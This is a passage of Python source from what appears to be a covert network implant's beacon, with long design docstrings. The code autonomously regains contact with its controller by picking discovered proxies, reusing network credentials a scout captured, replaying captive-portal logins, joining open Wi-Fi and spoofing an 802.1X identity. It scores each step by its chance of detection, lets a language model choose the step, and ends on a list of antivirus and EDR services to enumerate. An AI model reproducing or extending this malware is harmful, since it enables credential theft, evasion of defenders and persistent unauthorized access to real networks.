        """`p_detect` for this rung, moved by the evidence.

        One modifier per rung and no more, because each says something true
        of that rung alone: a port that authenticates is watched, so taking
        its identity is likelier to be noticed; a network that redirects
        every browser sees credential prompts answered all day, so
        borrowing one is less likely to be.
        """
        detect = float(prior)
        flags = self._egress_state()["flags"]
        if rung == 4 and "dot1x_seen" in flags:
            detect += float(self._way_out["dot1x_detect"])
        if rung == 2 and "portal_answered" in flags:
            detect += float(self._way_out["portal_detect"])
        return max(_WAY_OUT_P_MIN, min(_WAY_OUT_P_MAX, detect))

    def _way_out_hours_dark(self) -> float:
        """How long this outage has lasted, in hours, from the cycle count.

        The beacon's own interval and not a clock: `_stuck_cycles` is the
        one measure of an outage this process keeps, it survives nothing it
        should not, and a wall clock would make the curve above depend on
        an NTP a dropped implant cannot reach.

        **The interval through the same reader as every other number this
        arithmetic uses.** `_clamp_interval` bounds it now, and this does
        not rely on that: `self.interval` is the one input here that is
        not read from a file, so it was the one left with a bare
        `int()` -- and `int(inf)` raises `OverflowError` out of four
        methods of this arithmetic, out of `_way_out_publish_state`, out
        of `_beacon_loop`, which has no guard of its own and whose
        comment says these two cannot raise. That is round 13's Critical
        by a fifth route. A value this cannot use is read as the floor,
        which is the conservative direction: fewer hours dark is fewer
        points, and fewer points keeps the loud rungs shut.
        """
        interval = self._way_out_stamp(self.interval)
        if interval is None or interval < _MIN_INTERVAL:
            interval = float(_MIN_INTERVAL)
        return (self._stuck_cycles * max(1, int(min(interval,
                                                    _MAX_INTERVAL)))) / 3600.0

    def _way_out_read(self, name: str, version: int) -> Optional[dict]:
        """One of the handoff's files, or None. Raises nothing.

        **Only when it is this process's own**, which is the test
        `scout/trigger.py` applies to rung 4's request and nothing
        applied to the other five: `chmod` on the directory does not
        change its owner, so a local process that created `state_dir`
        first could still replace what is in it -- measured -- and a
        planted borrow file bought the next check-in a proxy of their
        choosing and one arbitrary POST. A copy of `handoff.ours`, for
        the reason every copy here is one.
        """
        if not self._way_out_state_dir:
            return None
        path = self._way_out_path(name)
        verdict = self._way_out_ours(path)
        if verdict is False:
            logger.warning(
                "way out: %s is not owned by this process (uid %d) or its "
                "directory is writable by somebody else, so it is not read: "
                "that file chooses what this implant does next",
                path, os.geteuid())
        if not verdict:
            return None
        try:
            with open(self._way_out_path(name), "rb") as handle:
                loaded = json.loads(handle.read().decode("utf-8"))
        except (OSError, ValueError, UnicodeDecodeError):
            return None
        if not isinstance(loaded, dict) or loaded.get("version") != version:
            return None
        return loaded

    @staticmethod
    def _way_out_ours(path: str) -> Optional[bool]:
        """Whether `path` and its directory are this process's own.

        A copy of `handoff.ours`, which is a copy of
        `trigger.IdentityTrigger._ours`: owned by this euid, not
        writable by group or other, on the file and on the directory
        holding it, and not a symlink.

        **`None` for a file that is not there**, which is the ordinary
        state of most of these: a reader that treated absent as refused
        logged a false sentence on every cycle and buried the one that
        would have been true.
        """
        try:
            found = os.lstat(path)
        except FileNotFoundError:
            return None
        except OSError:
            return False
        try:
            holder = os.lstat(os.path.dirname(path) or ".")
        except OSError:
            return False
        mine = os.geteuid()
        for entry in (found, holder):
            if (entry.st_uid != mine
                    or entry.st_mode & (stat.S_IWGRP | stat.S_IWOTH)):
                return False
        return not stat.S_ISLNK(found.st_mode)

    def _way_out_ensure_dir(self, directory: str,
                            repair_mode: bool = True) -> None:
        """The state directory, 0700 and this euid's. Raises on anything else.

        **One reader for two writers.** This stood inside
        `_way_out_write` and `_way_out_append_trail` had none, so the
        trail could only be written into a directory some *other* file
        had already created. `start()` calls `_way_out_sweep_radio`
        before anything writes a document, so on a first boot the
        sweep's own line -- the one that says whether an earlier run
        left the radio rung up -- hit `ENOENT` in the outer handler and
        became a log warning and nothing else. Reproduced: with the
        directory removed the trail file is not created and the append
        answers "could not be appended to ([Errno 2] ...)"; with it in
        place the same call writes the line.

        The same reading `handoff._ensure_dir` does, and for the same
        reasons: a directory somebody else made keeps its mode unless
        this tightens it, and a symlink to a directory answers `isdir`
        with True -- so a link planted at this name would have the root
        beacon writing its state wherever somebody else chose.

        **`repair_mode` is the one place the two writers differ**, and
        the difference has a reason rather than being an accident of
        factoring. A document writer replaces its whole file every
        time, so a loose mode on a directory it owns is a thing it can
        simply fix. The trail cannot: it is append-only, and a
        directory anybody could write means a stranger may already have
        swapped the file -- tightening the mode would not undo that, it
        would only erase the evidence that the condition existed. So
        the trail passes False and lets its own reading refuse, which
        is the ruling its warning already carries: "a trail somebody
        else can write is not evidence of anything".
        """
        try:
            found = os.lstat(directory)
        except OSError:
            found = None
        if found is None:
            os.makedirs(directory, mode=0o700, exist_ok=True)
            os.chmod(directory, 0o700)
        elif stat.S_ISLNK(found.st_mode):
            raise ValueError(
                "%s is a symbolic link, and following it would write "
                "this implant's state wherever somebody else chose"
                % directory)
        elif not stat.S_ISDIR(found.st_mode):
            raise ValueError("%s is not a directory" % directory)
        elif found.st_uid != os.geteuid():
            # `chmod` is not `chown`: a directory somebody else
            # created stays theirs, and 0700 then hands *them*
            # exclusive owner-rwx. Measured, so the mode was never
            # the guard it was documented as.
            raise ValueError(
                "%s belongs to uid %d and this process is uid %d, so "
                "tightening its mode would not take it back"
                % (directory, found.st_uid, os.geteuid()))
        elif stat.S_IMODE(found.st_mode) != 0o700 and repair_mode:
            os.chmod(directory, 0o700)

    def _way_out_write(self, name: str, document: dict) -> None:
        """One small JSON file 0600, whole or not at all. Raises nothing.

        The shape `tunnel/shell.py` writes its sidecar with: a scratch
        file in the same directory, fsynced, moved over the target, so the
        scout never reads half a document. A copy and not an import, for
        the reason at the top of this file.
        """
        scratch = self._way_out_stage(name, document)
        if scratch:
            self._way_out_commit(name, scratch)

    def _way_out_stage(self, name: str, document: dict) -> str:
        """The bytes on the disk under a scratch name, or "". Raises nothing.

        **The half that can fail.** Split out of `_way_out_write`
        because rung 4 needs the two halves apart: it tears rung 3's
        lease, address, association and client down *before* recording
        its request, on the ground that the identity is worthless while
        every socket is pinned to the radio's address. If the record
        then could not be written -- a read-only `/opt`, a full disk --
        the radio way out was gone, `main.py` never saw a request, and
        the implant had neither rung. Staging first leaves only the
        rename after the teardown, and a rename inside one directory
        cannot run out of space.

        Everything that can refuse is here: the directory reading,
        `mkstemp`, the write, the `fsync`. `ENOSPC` in particular
        reaches this and not the commit, because `mkstemp` creates a
        zero-byte file that succeeds on a full disk and the bytes are
        what fails.
        """
        path = self._way_out_path(name)
        scratch = ""
        try:
            # Three of the seven files are written here.
            directory = os.path.dirname(path)
            self._way_out_ensure_dir(directory)
            data = (json.dumps(document, sort_keys=True) + "\n").encode()
            descriptor, scratch = tempfile.mkstemp(
                prefix="." + name + ".", dir=directory)
            with os.fdopen(descriptor, "wb") as handle:
                handle.write(data)
                handle.flush()
                os.fsync(handle.fileno())
            os.chmod(scratch, 0o600)
            return scratch
        except Exception as exc:
            # One line, and the beacon carries on. A read-only /opt or a
            # full disk costs the operator the trail and nothing else.
            logger.warning(
                "way out: %s could not be written (%s), so the scout will "
                "not see this window. The beacon is unaffected", path, exc)
            if scratch:
                try:
                    os.unlink(scratch)
                except OSError:
                    pass
            return ""

    def _way_out_commit(self, name: str, scratch: str) -> None:
        """Move a staged file over its target. Raises nothing.

        The step that cannot fail for the reasons the staging can: both
        names are in the same directory, which is already known to exist
        and to be this euid's, and `os.replace` allocates nothing.

        **No answer, because neither caller could use one.** It
        returned a bool nobody read: `_way_out_write` has nothing to do
        with a failure beyond the log line, and rung 4 reads the file
        *back* afterwards -- which is the stronger question, since it
        also asks whether what landed is readable and this euid's. A
        mutation inverting the bool survived the suite, which is how an
        unread answer shows itself.
        """
        path = self._way_out_path(name)
        try:
            os.replace(scratch, path)
        except Exception as exc:
            logger.warning(
                "way out: %s was written but could not be moved into place "
                "(%s), so the scout will not see this window", path, exc)
            try:
                os.unlink(scratch)
            except OSError:
                pass

    def _egress_warn_tap_flags(self, number: int, rule: dict) -> None:
        """Name a rule that can never match because there is no scout.

        `dot1x_seen` and `portal_answered` were refused by name while
        nothing set them. The scout sets them now, so the refusal is gone
        -- but on a build where `c2.way_out` is off, a rule naming one is
        back to being a rule that can never fire. Said out loud rather
        than refused: `read_egress_policy` cannot see `c2.way_out`, and
        this is the same situation as a `gsocket` rule on a build with no
        carrier binary, which is tolerated.

        Not **dropped**, either, and that is the difference from the proxy
        case above. A rule the build guarantees will be refused costs the
        budget when it fires; a rule that can never match costs nothing,
        because it never matches. So the operator gets the sentence and
        keeps their numbering.
        """
        if self._way_out_enabled:
            return
        named = [name for name in rule.get("when", {}).get("flags", [])
                 if name in _WAY_OUT_TAP_FLAGS]
        if not named:
            return
        logger.warning(
            "The egress decider's rule %d names %s, which only the scout "
            "sets -- and c2.way_out is off on this build, so nothing here "
            "watches the tapped port and that rule can never match. Switch "
            "c2.way_out.enabled on, or write the rule against a leg's "
            "evidence instead", number, " and ".join(named))

    def _egress_state(self) -> dict:
        """This cycle's rescue evidence, in the names a rule says.

        The record as the team server renders it: one class per transport,
        with a leg that recorded nothing reading as `not_attempted`, which
        is what `_rescue_pack` packs for it. So a rule is written against
        the same five lines the operator reads in the panel, rather than
        against a second and narrower vocabulary.

        A plain dict and not this beacon, because the design fixes this
        shape: a decision engine that replaced the decision would be
        handed this and nothing else.
        """
        legs = {}
        for transport in _RESCUE_TRANSPORTS:
            klass = self._leg_status.get(transport, (0, 0))[0]
            # `_record_leg` clamps rather than validates, so a number no
            # class has is reachable in principle. Rendered as itself:
            # every name a rule may say was checked against
            # `_RESCUE_CLASSES` when the policy was read, so a number
            # cannot match one, and the log stays readable.
            legs[transport] = self._EGRESS_CLASS_NAMES.get(klass, str(klass))
        return {
            "legs": legs,
            "flags": [name for name, bit in _EGRESS_FLAG_BITS.items()
                      if self._rescue_flags & bit],
        }

    @staticmethod
    def _egress_holds(when: Dict[str, List[str]], state: dict) -> bool:
        """Whether one rule's condition holds against that evidence.

        Every key of a `when` has to hold, which `read_egress_policy`
        records and argues: adding a key can then only narrow, and that is
        the reading which cannot surprise somebody who is not there to be
        surprised.

        Within one key, a list of names is **any of these**. For a
        transport it could not be anything else -- a leg carries exactly
        one class, so "all of them" could never hold -- and `flags` is
        read the same way so that a list means one thing in this file
        rather than two. The cost is honest: "both flags at once" is not
        expressible, and two rules with one flag each is how a policy says
        "either".
        """
        for key, names in when.items():
            if key == _EGRESS_WHEN_FLAGS:
                if not any(name in state["flags"] for name in names):
                    return False
            elif key == _EGRESS_WHEN_ANY:
                if not any(klass in names for klass in state["legs"].values()):
                    return False
            elif state["legs"].get(key) not in names:
                return False
        return True

    def _egress_evaluate(self, state: dict) -> Optional[Tuple[int, dict]]:
        """The first rule `state` matches: its number in the file, and it.

        One argument in, one choice out, which is the shape the design
        fixes for a later decision engine. The order is the operator's and
        nothing here sorts or prefers: the first rule that holds *is* the
        policy, and that is also why a rule the gate dropped is simply not
        in this list rather than skipped over here.
        """
        for number, rule in self._egress_rules:
            if self._egress_holds(rule["when"], state):
                return number, rule
        return None

    def _egress_decide(self) -> Optional[str]:
        """Which verb this cycle's evidence chooses, or None for no rule.

        Three steps, and the first two are this project's:

          1. read the scout's document, if it is fresh;
          2. if it carries a recommendation for *this* evidence, take it;
          3. otherwise evaluate the operator's policy, exactly as before.

        So the beacon never blocks on inference, never imports a client,
        and behaves identically when the scout is absent -- which is what
        keeps this file stdlib-only and makes the model optional at
        runtime as well as in the plan.

        It reads `_leg_status`, `_rescue_flags`, the policy and the
        document, and no other state of this beacon: not the clock, not
        the budget, not the stuck counter, not which legs are configured.
        That narrowness is what made it the seam the previous design named
        for a decision engine, and the engine arriving has not widened it.

        `_egress_act` asks `_egress_choose` rather than this, because its
        one log line names what chose and this answer is that answer with
        the reason dropped. No match and no attempt are the same thing
        here: None, and a cycle in which the implant did nothing to itself.
        """
        chosen = self._egress_choose(self._egress_state())
        return chosen["verb"] if chosen is not None else None

    def _egress_choose(self, state: dict) -> Optional[dict]:
        """What this cycle's evidence chooses first, and what chose it.

        `{"verb", "chose", "rule", "argument", "p_success"}`, or None. The
        `chose` key is the whole reason this returns a mapping rather than
        a verb: the trail has to say whether the model or the policy
        picked, and a decision nobody can reconstruct is worse than a
        policy -- the policy at least names the rule that matched.

        The *first* of `_egress_candidates`, which is what `_egress_decide`
        answers with. `_egress_act` walks the whole list, because a rung
        the arithmetic refuses must not take the cycle with it.
        """
        for candidate in self._egress_candidates(state):
            return candidate
        return None

    def _egress_candidates(self, state: dict):
        """Every verb this cycle's evidence offers, in the order to try.

        The scout's recommendation first when there is a fresh one for
        this evidence -- it is the decision the model was asked for -- and
        then the operator's policy in their own order. The model's answer
        is a *proposal*, so a refused one falls through to the policy
        rather than ending the cycle: "the beacon degrades to the policy"
        is a claim this design makes in three places and it was not true
        of the code.
        """
        advice = self._way_out_recommendation(state)
        if advice is not None:
            yield {
                "verb": advice["verb"],
                "chose": "model",
                "rule": 0,
                "argument": advice.get("argument") or "",
                "p_success": advice.get("p_success"),
                "why": advice.get("why") or "",
            }
        for number, rule in self._egress_rules:
            if self._egress_holds(rule["when"], state):
                yield {"verb": rule["try"], "chose": "policy",
                       "rule": number, "argument": "", "p_success": None,
                       "why": "rule %d (when %s)" % (number, rule["when"])}

    def _egress_proxy_target(self) -> Optional[str]:
        """Which discovered proxy to select, or None if there is none to.

        The URL rather than the index, though `egress proxy` takes either:
        the two name the same list, and a URL is what makes the attempt's
        log line say which proxy was tried.

        The active one is skipped. `proxy_found` is set where a proxy that
        exists *refused us* -- see `_https_post` -- so a rule that chose
        this verb fired because the proxy in use is the problem, and
        selecting it again would spend an attempt confirming that. A PAC
        entry is skipped for the reason the verb itself refuses one: it
        names proxies rather than being one, so it could only ever spend
        an attempt on a refusal.

        No discovery is run here. The last one is what `egress proxy`
        selects from, and a policy that wants a fresh list says so with a
        `rediscover` rule above its `proxy` rule -- which is the operator
        ordering two attempts, not this method deciding to make one.
        """
        active = self._proxy.active or {}
        for candidate in self._proxy.proxies:
            url = candidate.get("url")
            if not url or candidate.get("is_pac"):
                continue
            if url == active.get("url"):
                continue
            return url
        return None

    def _egress_task(self, verb: str, argument: str = "") -> Optional[str]:
        """The task for `verb`, as an operator would type it, or None.

        None is an attempt declined rather than made: the rule holds and
        this host has nothing for it to work on. It costs no budget, so
        the latch behind the decider still brings the carrier up on that
        cycle.

        **`argument` is what the decision chose**, and carrying it is the
        design's central reason for a model here at all: once the moves
        take arguments -- which credential, which SSID -- the policy
        becomes a table nobody maintains. It was collected and dropped
        until a review said so, and every verb ran bare.

        A model wrote that string, so it is bounded here rather than
        trusted: whitespace would make `_exec_egress`'s split read it as a
        different verb's argument, and nothing downstream could tell. An
        argument with any in it is dropped and the verb runs bare, which
        every verb's own refusal can explain.

        `egress proxy`'s argument is still chosen *here* when the decision
        named none, because which proxy to try is a fact about this host
        rather than about the evidence -- and the decision has to stay
        narrow enough for something else to make it.
        """
        argument = (argument or "").strip()
        if argument and argument.split() != [argument]:
            logger.warning(
                "way out: the decision's argument for `egress %s` is %r, "
                "which carries whitespace and would be read as another "
                "verb's; the verb was run with none", verb, argument)
            argument = ""
        nothing = self._egress_nothing_to_work_on(verb, argument)
        if nothing:
            # Debug and not a warning: this is one line per stuck cycle for
            # as long as the rule keeps holding, and the section above says
            # what a per-cycle line costs on a channel nobody is reading.
            logger.debug(
                "egress decider: a rule chose `egress %s`%s and %s, so no "
                "attempt was made", verb,
                " " + repr(argument) if argument else "", nothing)
            return None
        if argument:
            return "%s %s" % (verb, argument)
        if verb != "proxy":
            return verb
        target = self._egress_proxy_target()
        if target is None:
            logger.debug(
                "egress decider: a rule chose `egress proxy` and discovery "
                "has found nothing on this host to select, so no attempt "
                "was made")
            return None
        return "proxy %s" % target

    def _egress_nothing_to_work_on(self, verb: str, argument: str = "") -> str:
        """Why this verb would refuse whatever happened, or "".

        **A refusal the situation guarantees must not cost an attempt.**
        This branch states that rule three times -- in `_egress_usable`
        twice and at the gate for `_EGRESS_TAPPED_VERBS` -- and four
        refusals of exactly that species sat inside their verbs instead,
        where `_egress_act` reaches them only after spending the budget.
        Measured: a `budget: 3` window spending all three on "this
        implant has asked once already", which is the state *immediately
        after rung 4 succeeds* and the one the design's own measurements
        record a model walking back into. And the cost is not only the
        attempt: `_egress_act` returns True on a refusal, so the gsocket
        latch behind it does not fire either -- three cycles with no
        attempt, no carrier, and a window that closes only when a leg
        delivers.

        So they are declines, through the same `None` the proxy verb
        already used: the candidate walk moves on to the quieter rule and
        the latch still gets its cycle. Each verb keeps its own refusal
        for the operator who types it by hand, which is where a sentence
        is worth more than a skipped cycle.

        **`argument` is part of the situation.** A decision carries one --
        which SSID, which credential, which discovered proxy -- and a
        review found the decline keyed on the verb alone, so a model
        naming a *closed* SSID or an account the scout never captured
        spent an attempt on a refusal this beacon could read off the
        files it was already holding. The three selecting verbs therefore
        ask the owners about the named thing and not only about the list.
        """
        argument = (argument or "").strip()
        # The prohibition first and for **every** proxy verb. It was
        # written inside the scout-verb branch and tested `credential`
        # alone, so `proxy` and `rediscover` -- the other two members of
        # `_EGRESS_PROXY_VERBS` -- spent an attempt each on a refusal the
        # *build* guarantees whenever a model named one, which
        # `_egress_usable` cannot filter because a recommendation does not
        # come through it.
        if verb in self._EGRESS_PROXY_VERBS and self._proxy_prohibited():
            return "this build's c2.proxy.mode forbids a proxy, and %s is "\
                   "aiming this implant at one" % (
                       "borrowing a credential" if verb == "credential"
                       else "what this verb does")
        if verb == "identity":
            if self._way_out_identity_spent or self._way_out_read(
                    _WAY_OUT_IDENTITY_NAME, _WAY_OUT_STATE_VERSION
            ) is not None:
                return "the rung is one-shot and has been asked already"
            document = self._way_out_document()
            if document is None:
                return "there is no fresh scout document to read the "\
                       "pre-spent fact from"
            if document.get("identity_pre_spent"):
                # One bool for two causes; see `_egress_identity`.
                return "the scout reports the rung already spent, either "\
                       "at boot through nac_bypass.enabled or by a request "\
                       "taken in an earlier window"
            # **A state directory this process cannot write.** The rung
            # is a request file and nothing else: with a read-only
            # `/opt` -- which is how this implant's own image mounts it
            # on some of the hardware the page lists -- `main.py` can
            # never see one, so the refusal is guaranteed and belongs
            # here rather than inside the verb, where it cost an
            # attempt of a budget of three.
            #
            # **`os.access` and no probe file.** A staged-and-removed
            # probe was tried here and is the wrong trade: it answers
            # more causes, and it costs an eighth name in the table this
            # page calls the forensic footprint of a device built to
            # look like an IP phone. `access(W_OK)` answers the
            # dominant cause correctly for the user this implant
            # actually runs as -- measured, False on a read-only mount
            # even for euid 0, which is the `/opt` this message names.
            # What it cannot see is a full disk, and a directory a local
            # attacker owns: for root it reports both as writable. Those
            # two cost one attempt of the window's budget and then meet
            # the staging in `_egress_identity`, which refuses with rung
            # 3 still up -- so they cost an attempt and never the way
            # out.
            #
            # `isdir` first, because a directory that is not there yet
            # is not a directory that cannot be written: `access`
            # answers False for a missing path, and the staging creates
            # it.
            if self._way_out_state_dir and os.path.isdir(
                    self._way_out_state_dir) and not os.access(
                        self._way_out_state_dir, os.W_OK):
                return ("%s cannot be written by this process, so the "
                        "request file the rung consists of would never "
                        "reach main.py" % self._way_out_state_dir)
        elif verb == "gsocket":
            if not self.gsocket_enabled:
                return "this build has no carrier to start"
            if self._gsocket_problem:
                # `_gsocket_start` latches this and nothing clears it for
                # the life of the process -- a missing or wrong-digest
                # binary, or the restart ceiling reached -- so every
                # further attempt is a refusal nothing on this host can
                # change. The restart *delay* is deliberately not here:
                # that one may pass.
                return "the carrier's leg is latched off and this process "\
                       "will not start another (%s)" % self._gsocket_problem
        elif verb == "radio":
            iface, why = self._radio_iface()
            if iface is None:
                return "this host has no radio the rung may use (%s)" % why
            document = self._way_out_document()
            if document is None:
                return "there is no fresh scout document, and the SSIDs it "\
                       "carries are what this rung chooses from"
            openly = self._radio_open_ssids(document)
            if not openly:
                return "the scout has seen no open SSID to associate with"
            if argument and argument not in openly:
                return "%r is not an SSID the scout saw open, and this rung "\
                       "associates with an open network only" % argument
            # **And a table the kernel will not let this rung write,
            # whatever gateway the lease turns out to name.** Measured,
            # with the install `ip route replace default via <gw> dev
            # <iface> table 100` against thirteen seeded tables: the
            # kernel resolves that gateway **inside table 100** and
            # refuses iff the best match for it is a `broadcast`,
            # `anycast` or `multicast` route -- `Error: Nexthop has
            # invalid gateway.`, exit 2. So:
            #
            #   broadcast default dev d0                   rc 2
            #   broadcast default dev d0 + 10.9.0.0/24     rc 0  (the
            #       connected route is more specific and wins)
            #   broadcast default tos 0x04 dev d0          rc 0  (the
            #       lookup is tos 0, so that route cannot match)
            #   broadcast default dev d0 metric 50         rc 2
            #   broadcast 10.9.0.0/24 dev d0               rc 2  (it
            #       covers the gateway)
            #   broadcast 10.9.0.255 dev d0                rc 0
            #   multicast 224.0.0.0/4 / anycast 10.9.0.7   rc 0
            #   multicast default / anycast default        rc 2
            #   blackhole / local / unreachable            rc 0
            #
            # The first form of this refusal declined on *any* line
            # whose first word was one of the three, which is five
            # wrong answers out of six: a multicast policy route, a
            # broadcast-address route, a `tos` default or a typed
            # default with a connected route beside it all had rung 3
            # declined for the life of the deployment -- and
            # `_way_out_out_of_order` gates rung 4 on rung 3's
            # *arithmetic*, not on rung 3 having been tried, so at hour
            # 7 the ladder reached the **irreversible** rung having
            # never once tried the reversible one that would have
            # worked. That inverts the ladder.
            #
            # This rung cannot know the gateway -- there is no lease
            # until it runs -- so it declines only what is **guaranteed**
            # for every gateway: a typed default at tos 0 with no other
            # route in the table, which every address resolves to. Any
            # other route in that table means this reader cannot
            # *prove* the refusal, so the only honest answer is to try.
            # Not "some gateway would work", which is what this comment
            # used to claim and is false: measured, with `broadcast
            # default dev d0` **and** `broadcast 10.9.0.0/24 dev d0` in
            # the table, every gateway is refused -- inside the prefix
            # and outside it -- and this declines nothing. So the
            # residual is the shapes that still cost an attempt they did
            # not need, and that is the right direction to be wrong in:
            # it spends one climb on the reversible rung rather than
            # skipping it, and skipping it walks the ladder to the
            # irreversible rung having never tried the reversible one.
            blocked = ("broadcast", "anycast", "multicast")
            code, output = self._radio_run(
                ["ip", "route", "show", "table", self._RADIO_TABLE],)
            if code == 0:
                lines = [line.split() for line in output.splitlines()
                         if line.strip() and not line.startswith(("\t", " "))]
                stops = [words for words in lines
                         if words[:1] and words[0] in blocked
                         and words[1:2] == ["default"] and "tos" not in words]
                if stops and len(lines) == len(stops):
                    return ("table %s holds `%s` and nothing else, so the "
                            "kernel will refuse this rung's gateway whatever "
                            "the lease names"
                            % (self._RADIO_TABLE, " ".join(stops[0])))
        elif verb == "proxy":
            # Only against a list that exists. `_egress_select_proxy`
            # falls back to a fresh discovery when `_proxy.proxies` is
            # empty, so a decline on an empty list would refuse a
            # selection that could still have worked.
            candidates = list(getattr(self._proxy, "proxies", None) or [])
            if argument and candidates:
                named = self._egress_proxy_named(argument, candidates)
                if named is None:
                    return "%r is neither an index of the discovered list "\
                           "nor a URL on it, and this verb selects only "\
                           "from that list" % argument
                if named.get("is_pac"):
                    # The same refusal `_egress_proxy_target` skips a PAC
                    # entry to avoid: it names proxies rather than being
                    # one, and nothing here reads one.
                    return "%r is a PAC URL, which names proxies rather "\
                           "than being one, and this verb cannot select "\
                           "it" % argument
        elif verb in self._EGRESS_SCOUT_VERBS:
            borrow, refusal = self._egress_borrow("anything")
            if borrow is None:
                # The refusal's own sentence, because `_egress_borrow`
                # answers for several reasons -- no file, a version this
                # implant does not know, a capture from a previous
                # outage, a radio lease held -- and a decline that named
                # one of them for all of them would send a reader after
                # the wrong thing.
                return refusal.replace("[error] ", "").strip()
            if verb == "credential":
                usable = self._borrowable_credentials(borrow)
                if not usable:
                    # The shape and not one of its four fields: the owner
                    # requires a kind, an account, a password and the
                    # proxy the password was sent to, and a sentence that
                    # named the password for all four was false about a
                    # document missing the kind -- which sends whoever
                    # reads the log to the scout's capture instead of to
                    # the document.
                    return "none of the credentials the scout captured is "\
                           "usable: one needs a kind, an account, a "\
                           "password and the proxy it was sent to, and that "\
                           "proxy has to be on this network"
                if argument and self._egress_credential_named(
                        argument, usable) is None:
                    return "%r is neither a number of the scout's usable "\
                           "credentials nor an account among them" % argument
            if verb == "portal" and self._replayable_portal(borrow) is None:
                return "the scout has not seen the host get past a portal "\
                       "this rung could replay"
        return ""

    @staticmethod
    def _egress_proxy_named(target: str, candidates: list):
        """The discovered candidate `target` selects, or None.

        One reader for the index-or-URL rule, so `_egress_select_proxy`
        and the decline that spares it an attempt cannot disagree about
        what is selectable -- the round-ten ruling, which is that a
        decline asks the owner of the fact rather than re-deriving it.
        """
        if target.isdecimal():
            # Bounded before `int()`, and the bound is not cosmetic:
            # `int()` of a decimal string longer than 4300 digits
            # **raises** on Python 3.10.7 and later, and this runs from
            # `_egress_task` -- outside the `try` that `_egress_act`
            # wraps `_exec_egress` in, on a bare thread target. The
            # suite runs on 3.9, where the limit does not exist; the
            # implant's own venv on the shipped image is 3.11. Nine
            # digits is longer than any list this selects from, and a
            # longer one selects nothing either way.
            #
            # **A mutation that removes these two lines cannot be killed
            # on 3.9**, and that is recorded here rather than engineered
            # away, as two other by-construction survivors on this
            # branch are: the answer is None with or without them, and
            # the difference is a raise that only the newer interpreter
            # produces. See the test, which says the same.
            if len(target) > 9:
                return None
            index = int(target)
            return candidates[index - 1] if 1 <= index <= len(candidates) \
                else None
        for candidate in candidates:
            if candidate.get("url") == target:
                return candidate
        return None

    @staticmethod
    def _egress_credential_named(target: str, usable: list):
        """The usable credential `target` selects, or None.

        An empty `target` selects the first, which is what `egress
        credential` with no argument has always done; the decline only
        asks when a decision named one.
        """
        if not target:
            return usable[0] if usable else None
        if target.isdecimal():
            # Bounded for the reason `_egress_proxy_named` gives: `int()`
            # raises above 4300 digits on 3.10.7+, outside the guard.
            if len(target) > 9:
                return None
            index = int(target)
            return usable[index - 1] if 1 <= index <= len(usable) else None
        for entry in usable:
            if entry.get("user") == target:
                return entry
        return None

    def _egress_act(self) -> bool:
        """Make at most one autonomous attempt to get out; did it make one?

        Called from the stuck branch of `_beacon_loop`, after the rescue
        has had its chance -- the order matters and that branch says why.
        False is every reason there is not to act: the decider is off, it
        is too early in this window, the team server answered, the budget
        is spent, no rule holds, or the rule that holds has nothing to
        work on. The branch reads that False as "the latch is the
        carrier's fallback this cycle".

        **Never raises**, for the reason `_gsocket_start` gives: this runs
        on the beacon thread inside a loop with no guard of its own, so an
        exception here would cost the implant its loop -- which is worse
        than any failed attempt.
        """
        if not self._egress_enabled:
            return False
        if self._stuck_cycles < self._EGRESS_FIRST_ACTING_CYCLE:
            return False
        if self._rescue_answered:
            return False
        if self._egress_spent >= self._egress_budget:
            return False
        state = self._egress_state()
        chosen = numbers = task = None
        # **Every candidate, not only the first.** The gate used to end the
        # cycle the moment it refused whatever was chosen, so one loud
        # rule -- or a model that keeps naming `identity`, which this
        # design's own measurements record it doing -- silenced every
        # quieter rule below it for hours. A rung the arithmetic refuses
        # costs nothing, so the next candidate gets the cycle: that is
        # what "the beacon degrades to the policy" has to mean to be true.
        #
        # And the same for a candidate that *declines* -- `_egress_task`
        # returning None, which is the rule holding with nothing on this
        # host for it to work on. It is resolved inside this walk for that
        # reason: resolved after it, a `proxy` rule on a host where
        # discovery has found nothing ended the cycle, so the `rediscover`
        # rule under it -- the one that would have given it a candidate --
        # was never reached.
        for candidate in self._egress_candidates(state):
            allowed, priced = self._way_out_allows(
                candidate["verb"], candidate.get("p_success"))
            if allowed:
                task = self._egress_task(candidate["verb"],
                                         candidate.get("argument") or "")
                if task is None:
                    continue
                chosen, numbers = candidate, priced
                break
            logger.warning(
                "Egress decider: %s chose `egress %s` after %d stuck "
                "cycle(s), and the arithmetic refuses it -- %s. Nothing was "
                "attempted, no budget was spent, and the next candidate of "
                "this cycle is tried instead",
                candidate["chose"], candidate["verb"], self._stuck_cycles,
                priced["why"])
        if chosen is None or task is None:
            return False
        verb = chosen["verb"]

        # Spent before the attempt and not after, so that whatever the
        # verb does -- including raising -- this window is one attempt
        # nearer its bound. The alternative is a verb that fails in a new
        # way costing nothing and being tried again every cycle.
        self._egress_spent += 1
        try:
            outcome = self._exec_egress(task)
        except Exception as exc:
            # Spelled as `_execute_task` spells it, since this is the same
            # dispatch answering the same way, and it is the operator who
            # reads both.
            outcome = "[exception: %s]" % exc
        # One line, and everything an operator needs from it: what chose
        # and why, the verb as they would have typed it, the rung and the
        # numbers that let it through, what this window has now spent, and
        # what came back. The outcome is the verb's own answer, which is
        # deliberately about what was *changed* and not about whether the
        # implant can now get out -- the next cycle's legs report that.
        logger.warning(
            "Egress decider: no upstream leg has delivered for %d cycles, so "
            "the %s chose `egress %s` (%s)%s -- attempt %d of %d in this "
            "stuck window. It answered: %s",
            self._stuck_cycles, chosen["chose"], task, chosen["why"],
            ", allowed by " + numbers["why"] if numbers.get("row") else "",
            self._egress_spent, self._egress_budget, outcome)
        # The trail's line, into the window's own file and onto the trail
        # itself. The trail outlives this window: it is what makes a
        # burned implant a lesson instead of a mystery.
        self._way_out_record_attempt({
            "chose": chosen["chose"],
            "rule": chosen["rule"],
            "why": chosen["why"],
            "verb": verb,
            "argument": task[len(verb):].strip(),
            "task": task,
            "gate": numbers,
            "spent": self._egress_spent,
            "budget": self._egress_budget,
            "evidence": self._egress_state(),
            "outcome": outcome,
        })
        return True

    # ── AV / EDR enumeration ──

    _AV_SERVICES_WIN = [
        ("WinDefend", "Windows Defender", "av"),
        ("Sense", "Defender for Endpoint (EDR)", "edr"),
        ("CbDefense", "Carbon Black Defense", "edr"),
        ("CbDefenseSensor", "Carbon Black Sensor", "edr"),
        ("CSFalconService", "CrowdStrike Falcon", "edr"),
        ("SentinelAgent", "SentinelOne", "edr"),
        ("SentinelStaticEngine", "SentinelOne Static", "edr"),
        ("cyabortsvc", "Cortex XDR", "edr"),
